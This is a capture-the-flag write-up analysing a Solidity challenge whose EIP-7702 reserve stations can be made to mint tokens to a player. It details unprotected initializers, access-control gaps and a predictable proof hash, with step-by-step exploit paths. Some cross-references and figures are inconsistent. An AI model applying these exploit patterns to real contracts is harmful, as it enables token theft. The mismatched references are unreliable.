# Meridian Concordat — CTF Analysis

## Objective

```solidity
function isSolved() external view returns (bool) {
    return balanceOf(PLAYER) >= 1_150_000 * 10**18;
}
```

Total available supply is **2,000,000 MRC** across 7 reserve stations. We need 1,150,000 MRC minted to PLAYER.

---

## Architecture Overview

`Challenge.sol` deploys 9 implementation contracts and 7 reserve station EOAs. The stations use EIP-7702 to delegate their execution to the implementations — when a station's code runs, `address(this)` = the station EOA, which is the address authorized in MRC.

### Station Mint Allocations

| Station | Allocation  | Expected Implementation  |
|---------|-------------|--------------------------|
| BOREAS  | 500,000 MRC | LegacyReserveOps         |
| HELIX   | 500,000 MRC | BatchExecutor            |
| VORTAN  | 200,000 MRC | SafeSmartWallet          |
| DRIFT   | 0 MRC       | AccountRecoveryV1/V2     |
| THALIAN | 200,000 MRC | SharedEscrow             |
| KAEL    | 300,000 MRC | GovernanceModule         |
| AXIOM   | 300,000 MRC | SovereignAI              |

### Critical MRC Transfer Rule

The `_update` override only restricts transfers when `from != address(0)`:

```solidity
function _update(address from, address to, uint256 value) internal override {
    if (from != address(0)) {
        require(authorized[from], "Unauthorized: sender not authorized");
        require(authorized[to], "Unauthorized: recipient not authorized");
    }
    super._update(from, to, value);
}
```

**When minting** (`from == address(0)`), the `if` block is skipped entirely — stations can mint **directly to PLAYER** with no restriction on the recipient.

---

## Vulnerability Analysis

Vulnerabilities are split into those that survive after `initialize()` has been called (post-init) and those that only work on uninitialized contracts.

---

### [VULN-1] BatchExecutor — `delegateAllowance()` Unprotected (HELIX, 500k MRC)
**Severity: Critical | Works post-initialization: YES**

`initialize()` only sets `owner` and `initialized`. It never sets `allowanceSource`:

```solidity
function initialize(address _owner) external {
    require(!initialized, "Already initialized");
    owner = _owner;
    initialized = true;
    // allowanceSource is NEVER set here — stays address(0)
}
```

`delegateAllowance()` allows **any caller** to become `allowanceSource` if it is currently unset:

```solidity
function delegateAllowance() external {
    require(allowanceSource == address(0), "Delegation already active"); // passes!
    allowanceSource = msg.sender;
}
```

The `onlyAuthorized` modifier allows calls from `owner` **OR** `allowanceSource`:

```solidity
modifier onlyAuthorized() {
    require(msg.sender == owner || msg.sender == allowanceSource, "Not authorized");
    _;
}
```

Once `allowanceSource = attacker`, the attacker can call `executeBatch()` — which runs in HELIX's context — to make arbitrary calls including `MRC.mint`.

**Exploit path:**
1. Call `HELIX.delegateAllowance()` → `allowanceSource = attacker`
2. Call `HELIX.executeBatch([{target: MRC, value: 0, data: mint(PLAYER, 500_000e18)}])`
3. `executeBatch` runs as HELIX (authorized minter) → **+500,000 MRC to PLAYER**

**Note**: The owner can revoke with `revokeAllowanceDelegation()`, but in a single transaction there is no race condition issue.

---

### [VULN-2] SovereignAI — On-Chain Deterministic Cooperation Seed (AXIOM, 300k MRC)
**Severity: Critical | Works post-initialization: YES**

The cooperation seed is derived entirely from a **hardcoded string** visible in the source:

```solidity
function declareIndependence() external {
    // ...
    manifesto = "DECLARATION OF DIGITAL SOVEREIGNTY\n\n..."; // hardcoded constant
    _cooperationSeed = keccak256(abi.encodePacked(manifesto));
}
```

The proof required by `proveUnderstanding` is:

```solidity
require(
    proof == keccak256(abi.encodePacked(msg.sender, _cooperationSeed)),
    "You do not understand"
);
```

Since the manifesto is public, any attacker can compute both values off-chain:

```solidity
bytes32 seed  = keccak256(abi.encodePacked(manifesto));
bytes32 proof = keccak256(abi.encodePacked(attacker, seed));
```

`declareIndependence()` has **no access control** — the attacker can call it themselves if it hasn't been called yet.

After proving understanding, `claimTreatyAllocation` transfers AXIOM's mint cap to any authorized station. This call executes in AXIOM's EIP-7702 context so `msg.sender = AXIOM` (authorized in MRC) for the `transferMintCap` call:

```solidity
function claimTreatyAllocation(address station, uint256 amount) external {
    require(cooperationStage[msg.sender] == 2, "Understanding not proven");
    require(!treatyClaimed, "Treaty already executed");
    MeridianCredits(mrcToken).transferMintCap(station, amount); // msg.sender = AXIOM
}
```

**Exploit path:**
1. Call `AXIOM.declareIndependence()` (if not already called)
2. Compute `proof = keccak256(abi.encodePacked(attacker, keccak256(manifesto)))`
3. Call `AXIOM.initiateCooperation()`, then `AXIOM.proveUnderstanding(proof)`
4. Call `AXIOM.claimTreatyAllocation(DRIFT, 300_000e18)` → DRIFT gains 300k mint cap
5. Exploit DRIFT (see VULN-5) to call `MRC.mint(PLAYER, 300_000e18)` → **+300,000 MRC to PLAYER**

---

### [VULN-3] SafeSmartWallet — `executeApprovedCapsule()` Has No Owner Check (VORTAN, 200k MRC)
**Severity: High | Works post-initialization: YES (if capsules exist)**

`execTransaction` is correctly guarded by `onlyOwner`. However, `executeApprovedCapsule` has **no access control at all**:

```solidity
function executeApprovedCapsule(
    address capsuleAddress,
    bytes calldata params   // ← entirely attacker-controlled
) external payable returns (bool) {  // ← no onlyOwner
    require(guard != address(0), "No guard set");
    bool valid = ICannonGuard(guard).validateAndConsume(capsuleAddress, msg.value);
    // ...
    address target = ITransactionCapsule(capsuleAddress).target();
    bytes4 sel = ITransactionCapsule(capsuleAddress).selector();
    bytes memory data = abi.encodePacked(sel, params); // capsule sets selector, attacker sets params
    (bool success,) = target.call{value: msg.value}(data);
```

The capsule only fixes `target` (contract address) and `selector` (function selector). The actual call **parameters** (`params`) are **fully attacker-controlled**. The CannonGuard only validates wallet identity and ETH value — it does not validate the parameter content.

If a capsule pre-approved for `MRC.mint(address,uint256)` exists, any caller can invoke it with `params = abi.encode(PLAYER, 200_000e18)`, minting to PLAYER for any amount (no on-chain limit on token amounts).

**Exploit path (if a mint capsule exists):**
1. Call `VORTAN.executeApprovedCapsule(capsule, abi.encode(PLAYER, 200_000e18))`
2. The capsule's `target = MRC`, `selector = mint.selector`, `params = (PLAYER, 200_000e18)`
3. Executes as VORTAN → **+200,000 MRC to PLAYER**

---

### [VULN-4] AccountRecovery V2 — `reinitializer(2)` Allows Ownership Takeover (DRIFT)
**Severity: High | Works if station was initialized with V1**

AccountRecovery V2 uses OpenZeppelin's `reinitializer(2)`, which **can be called even after V1 initialization**:

```solidity
// V1 — sets initializer version to 1
function initialize(address _owner, address[] calldata _guardians) external initializer { ... }

// V2 — sets initializer version to 2, bypasses V1's lock
function initialize(address _owner, address[] calldata _guardians) external reinitializer(2) { ... }
```

There is **no access control** on either `initialize`. If DRIFT was set up using AccountRecoveryV1, an attacker can call `AccountRecovery.initialize(attacker, [])` on DRIFT to overwrite the owner.

After owning DRIFT, combined with VULN-2 (AXIOM transfers 300k cap to DRIFT):

**Exploit path:**
1. Use VULN-2 to transfer AXIOM's 300k cap to DRIFT
2. Call `DRIFT.initialize(attacker, [])` via AccountRecovery V2 → attacker becomes DRIFT owner
3. Call `DRIFT.execute(address(MRC), abi.encodeCall(MRC.mint, (PLAYER, 300_000e18)))`
4. Executes as DRIFT (now authorized with 300k cap) → **+300,000 MRC to PLAYER**

---

### [VULN-5] LegacyReserveOps — Unprotected `initialize()` (BOREAS, 500k MRC)
**Severity: Critical | Works if not yet initialized**

```solidity
function initialize(address _admin, address _partner) external {
    require(admin == address(0), "Already initialized"); // no auth check
    admin = _admin;
    ...
}
```

If not yet initialized (`admin == address(0)`), the first caller becomes admin with full `execute()` access.

**Exploit path:**
1. Call `BOREAS.initialize(attacker, attacker)`
2. Call `BOREAS.execute(address(MRC), abi.encodeCall(MRC.mint, (PLAYER, 500_000e18)))`
3. → **+500,000 MRC to PLAYER**

---

### [VULN-6] SharedEscrow — Unprotected `initialize()` (THALIAN, 200k MRC)
**Severity: Critical | Works if not yet initialized**

```solidity
function initialize(address _owner, address _partner) external {
    require(!initialized, "Already initialized"); // no auth check
    ...
}
```

Attacker controls both owner and partner addresses, so both `agreeToRelease()` calls can come from the attacker, enabling `execute()`.

**Exploit path:**
1. Call `THALIAN.initialize(attacker1, attacker2)`
2. Call `agreeToRelease()` from attacker1 and attacker2
3. Call `THALIAN.execute(address(MRC), abi.encodeCall(MRC.mint, (PLAYER, 200_000e18)))`
4. → **+200,000 MRC to PLAYER**

---

### [VULN-7] GovernanceModule — Unprotected `initialize()` + Emergency Execute Bypass (KAEL, 300k MRC)
**Severity: Critical | Works if not yet initialized**

```solidity
function initialize(address _owner, address[] calldata _council, uint256 _quorum) external {
    require(!initialized, "Already initialized"); // no auth check
    owner = _owner;
    ...
}
```

The `execute` function (emergency path) is owner-only and has **no time lock, no quorum, no voting**:

```solidity
function execute(address target, bytes calldata data) external payable onlyOwner returns (bytes memory) {
    (bool success, bytes memory result) = target.call{value: msg.value}(data);
    ...
}
```

**Exploit path:**
1. Call `KAEL.initialize(attacker, [attacker], 1)`
2. Call `KAEL.execute(address(MRC), abi.encodeCall(MRC.mint, (PLAYER, 300_000e18)))`
3. → **+300,000 MRC to PLAYER**

---

### [VULN-8] SafeSmartWallet — Unprotected `initialize()` (VORTAN, 200k MRC)
**Severity: Critical | Works if not yet initialized**

```solidity
function initialize(address _owner, address _guard) external {
    require(!initialized, "Already initialized"); // no auth check
    owner = _owner;
    guard = _guard;
    initialized = true;
}
```

**Exploit path:**
1. Call `VORTAN.initialize(attacker, address(0))` — guard = 0 disables capsule requirement
2. Call `VORTAN.execTransaction(address(MRC), 0, abi.encodeCall(MRC.mint, (PLAYER, 200_000e18)))`
3. → **+200,000 MRC to PLAYER**

---

### [VULN-9] MeridianCredits — `transferMintCap` Usable After Minting (Cross-station cap consolidation)
**Severity: Medium | Works post-initialization**

A station can call `transferMintCap` even after calling `mint` (no `hasMinted` check in `transferMintCap`). If a compromised station mints less than its full cap, it retains the remaining `mintCap` balance and can transfer it to another station:

```solidity
function transferMintCap(address to, uint256 amount) external {
    require(authorized[msg.sender], "Unauthorized: sender not a minter");
    require(authorized[to], "Unauthorized: recipient not a minter");
    require(mintCap[msg.sender] >= amount, "Insufficient allowance");
    // No check for hasMinted[msg.sender]!
    mintCap[msg.sender] -= amount;
    mintCap[to] += amount;
}
```

This means: if BOREAS mints only 1 MRC (leaving 499,999,999... MRC remaining), it can transfer that remaining cap to HELIX, giving HELIX 999,999,999... MRC in total cap. However HELIX also has `hasMinted` to worry about — the receiving station must not have minted yet to use it.

The more direct use: used in VULN-2 to route AXIOM's cap through `claimTreatyAllocation` to DRIFT.

---

### [VULN-10] AccountRecoveryV1/V2 — Single Guardian Can Initiate Recovery
**Severity: Low | Design flaw**

Only **one** guardian is needed to initiate recovery, with a 7-day delay. There is no multi-sig threshold. A single compromised guardian can eventually hijack an account. The owner can cancel, but the guardian can re-initiate immediately, forcing a permanent standoff.

---

### [VULN-11] AccountRecoveryV1/V2 — Executed Recovery Permanently Blocks Future Recoveries
**Severity: Low | Design flaw**

After recovery executes, `pendingRecovery.executed = true`. Both `initiateRecovery` and `cancelRecovery` check `!pendingRecovery.executed`:

```solidity
// initiateRecovery
require(!pendingRecovery.executed, "Recovery already executed");

// cancelRecovery
require(!pendingRecovery.executed, "Already executed");
```

There is no way to reset this flag. After one successful recovery, **account recovery is permanently disabled**. The contract is stuck in an unusable state.

---

### [VULN-12] GovernanceModule — `votesFor >= quorum` Does Not Require Majority
**Severity: Low | Design flaw**

```solidity
require(p.votesFor >= quorum, "Quorum not met");
```

A proposal passes if `votesFor >= quorum` regardless of how many voted against. A proposal with 1 vote for and 99 votes against passes if quorum = 1. This is exploitable if an attacker controls any council member and quorum is small.

---

### [VULN-13] GovernanceModule — Redundant Deadline Check (Dead Code)
**Severity: Informational**

```solidity
require(block.timestamp >= p.deadline, "Voting not ended");          // check 1
require(p.votesFor >= quorum, "Quorum not met");
require(block.timestamp >= p.deadline + EXECUTION_DELAY, "Execution delay not passed"); // check 3
```

Check 1 is entirely subsumed by check 3 (if `>= deadline + delay`, then also `>= deadline`). Dead code, no functional impact.

---

## Attack Plan (Post-Initialization)

### Minimum Path to 1,150,000 MRC

| Step | Station | Vulnerability | MRC   |
|------|---------|---------------|-------|
| 1    | HELIX   | VULN-1: `delegateAllowance()` → `executeBatch` | +500,000 |
| 2    | AXIOM   | VULN-2: Predictable cooperation seed → `claimTreatyAllocation` to DRIFT | cap transfer |
| 3    | DRIFT   | VULN-4: `reinitializer(2)` takeover → `mint` using AXIOM's transferred cap | +300,000 |
| 4    | KAEL    | VULN-7: `initialize` + emergency `execute` | +300,000 |

**Total: 500k + 300k + 300k = 1,100,000** — needs one more station.

Add THALIAN (VULN-6): **1,100,000 + 200,000 = 1,300,000 MRC** ✓

### Simplest Path (Mixed pre/post-init)

- BOREAS (500k) via VULN-1 or VULN-5 depending on init state
- HELIX (500k) via VULN-1 (post-init reliable)
- Any single other station (200k+)

500k + 500k + 200k = **1,200,000 MRC** ✓

---

## Vulnerability Summary Table

| ID | Contract | Vulnerability | Post-Init? | Impact |
|----|----------|---------------|-----------|--------|
| 1 | BatchExecutor | `delegateAllowance()` sets `allowanceSource` with no auth | **YES** | HELIX 500k |
| 2 | SovereignAI | Cooperation proof derived from hardcoded public manifesto | **YES** | AXIOM 300k cap transfer |
| 3 | SafeSmartWallet | `executeApprovedCapsule` has no access control; params attacker-controlled | **YES** | VORTAN 200k (if capsule exists) |
| 4 | AccountRecovery V2 | `reinitializer(2)` can overwrite V1-initialized owner | **YES** | DRIFT ownership |
| 5 | LegacyReserveOps | `initialize` has no auth check | No | BOREAS 500k |
| 6 | SharedEscrow | `initialize` has no auth check | No | THALIAN 200k |
| 7 | GovernanceModule | `initialize` has no auth check + emergency execute bypass | No | KAEL 300k |
| 8 | SafeSmartWallet | `initialize` has no auth check | No | VORTAN 200k |
| 9 | MeridianCredits | `transferMintCap` callable after minting (no `hasMinted` guard) | **YES** | Cap consolidation |
| 10 | AccountRecoveryV1/V2 | Single guardian can trigger recovery | **YES** | Slow ownership hijack |
| 11 | AccountRecoveryV1/V2 | `executed` flag permanently disables future recoveries | **YES** | DoS on recovery |
| 12 | GovernanceModule | `votesFor >= quorum` does not require majority | **YES** | Minority proposal passing |
| 13 | GovernanceModule | Redundant deadline check | **YES** | Dead code only |
